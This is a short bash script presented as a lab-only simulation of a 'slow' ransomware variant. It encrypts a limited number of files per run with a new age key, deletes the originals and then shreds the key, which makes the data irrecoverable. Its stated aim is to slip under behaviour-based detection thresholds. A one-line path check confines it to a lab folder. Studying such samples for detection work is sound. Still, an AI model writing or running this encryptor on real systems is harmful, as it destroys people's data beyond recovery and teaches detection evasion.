#!/usr/bin/env bash
# slow_variant.sh: LAB ONLY. An "adapted" encryptor: encrypts at most N files per run, uses a .lck extension,
# leaves no note. Shows how an attacker can slip under a simple behavior threshold, and what that costs them.
set -euo pipefail
target=${1:-/srv/examplevet/lab7/share}; n=${2:-15}
[[ $(realpath "$target") == /srv/examplevet/lab7/share ]] || { echo "refusing: lab folder only" >&2; exit 2; }
kdir=$(mktemp -d); age-keygen -o "$kdir/k" 2>/dev/null; pub=$(grep -o 'age1[0-9a-z]*' "$kdir/k")
find "$target" -type f ! -name '*.lck' | head -n "$n" | while read -r f; do age -r "$pub" -o "$f.lck" "$f" && rm -f "$f"; done
shred -u "$kdir/k"; rmdir "$kdir"
echo "encrypted $n files this run (lab simulation)"
